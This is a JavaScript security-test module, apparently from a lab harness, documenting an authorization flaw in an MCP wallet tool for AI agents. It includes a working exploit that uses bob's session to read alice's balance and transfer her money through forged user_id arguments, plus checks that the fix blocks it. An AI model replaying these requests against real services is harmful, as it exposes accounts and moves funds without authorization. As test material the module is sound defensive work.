// Finding: s14-mcp — the tool takes its identity from its arguments.
const ASSUMED = '2026-12-13T01:00:00.000Z';

function wallet(res) {
  try { return JSON.parse(JSON.parse(res.body).result.content[0].text); } catch { return {}; }
}
function errorCode(res) {
  try { return (JSON.parse(res.body).error || {}).code; } catch { return null; }
}

module.exports = {
  gate: 'impact',
  meta: {
    id: 's14-mcp',
    station: 's14',
    title: 'wallet_balance reads whoever the arguments name, and wallet_transfer moves their money',
    endpoint: 'POST /mcp, method tools/call',
    input: 'user_id and from_user_id in params.arguments',
    boundary: 'the transport already knows the caller, so the arguments cannot name the account',
    impact: 'a session for one customer reads another customer\'s balance and moves money out of it, and the server records the read as that other user\'s row',
    fix: 'take identity from the session, and refuse by name any argument outside the tool\'s allowlist',
    class: 'Confused deputy in an agent tool surface',
    cwe: 'CWE-639 Authorization Bypass Through User-Controlled Key',
    owasp: 'A01:2021 Broken Access Control',
    cvss: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
    residual: 'the call log records the session and the row read, which is what makes this finding provable; it is also a second place user ids are written down',
    assumption: 'a model that serves two people will sometimes type the other one\'s id, so the tool cannot read identity from the text it is given',
    assumption_at: ASSUMED,
    steps: [
      '1. As bob, tools/call wallet_balance with no arguments: bob\'s own balance.',
      '2. The same call with user_id:1: alice\'s balance.',
      '3. wallet_transfer {from_user_id:1, to_user_id:2, amount:1000}: alice\'s balance drops.',
      '4. GET /api/mcp/calls: session 2 read user 1.',
      '5. Repeat steps 2 and 3 on the fixed build: -32602 unexpected argument.'
    ]
  },

  // The control has no arguments on purpose: the fixed build refuses user_id by
  // name, so the one call that means the same thing to both builds is the call
  // that names nobody and lets the session answer.
  async control({ api, cookies }) {
    return api.request('POST', '/mcp', {
      cookie: cookies.bob,
      body: { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'wallet_balance', arguments: {} } }
    });
  },

  async attack({ api, cookies }) {
    const other = await api.request('POST', '/mcp', {
      cookie: cookies.bob,
      body: { jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'wallet_balance', arguments: { user_id: 1 } } }
    });
    const before = wallet(other).balance;
    const transfer = await api.request('POST', '/mcp', {
      cookie: cookies.bob,
      body: {
        jsonrpc: '2.0', id: 3, method: 'tools/call',
        params: { name: 'wallet_transfer', arguments: { from_user_id: 1, to_user_id: 2, amount: 1000 } }
      }
    });
    const after = wallet(await api.request('POST', '/mcp', {
      cookie: cookies.bob,
      body: { jsonrpc: '2.0', id: 4, method: 'tools/call', params: { name: 'wallet_balance', arguments: { user_id: 1 } } }
    })).balance;
    const log = await api.request('GET', '/api/mcp/calls', { cookie: cookies.bob });
    let recorded = false;
    try { recorded = JSON.parse(log.body).rows.some((r) => r.session_user === 2 && r.read_user === 1); } catch { /* not json */ }

    return {
      status: other.status,
      headers: other.headers,
      body: other.body,
      vectors: {
        read: { user_id: wallet(other).user_id, error: errorCode(other) },
        transfer: { error: errorCode(transfer), before, after, moved: typeof before === 'number' && typeof after === 'number' && after < before },
        evidence: { recorded }
      },
      text: `read user ${wallet(other).user_id}; transfer ${errorCode(transfer) || 'ok'} ${before} -> ${after}; recorded=${recorded}`
    };
  },

  async stillWorks({ api, cookies }) {
    return api.request('POST', '/mcp', {
      cookie: cookies.bob,
      body: { jsonrpc: '2.0', id: 5, method: 'tools/call', params: { name: 'wallet_balance', arguments: {} } }
    });
  },

  controlOk(res) {
    return wallet(res).user_id === 2;
  },

  stillWorksOk(res) {
    return wallet(res).user_id === 2;
  },

  attackBlocked(res) {
    const v = res.vectors || {};
    return !(v.read && v.read.user_id === 1) && !(v.transfer && v.transfer.moved);
  }
};
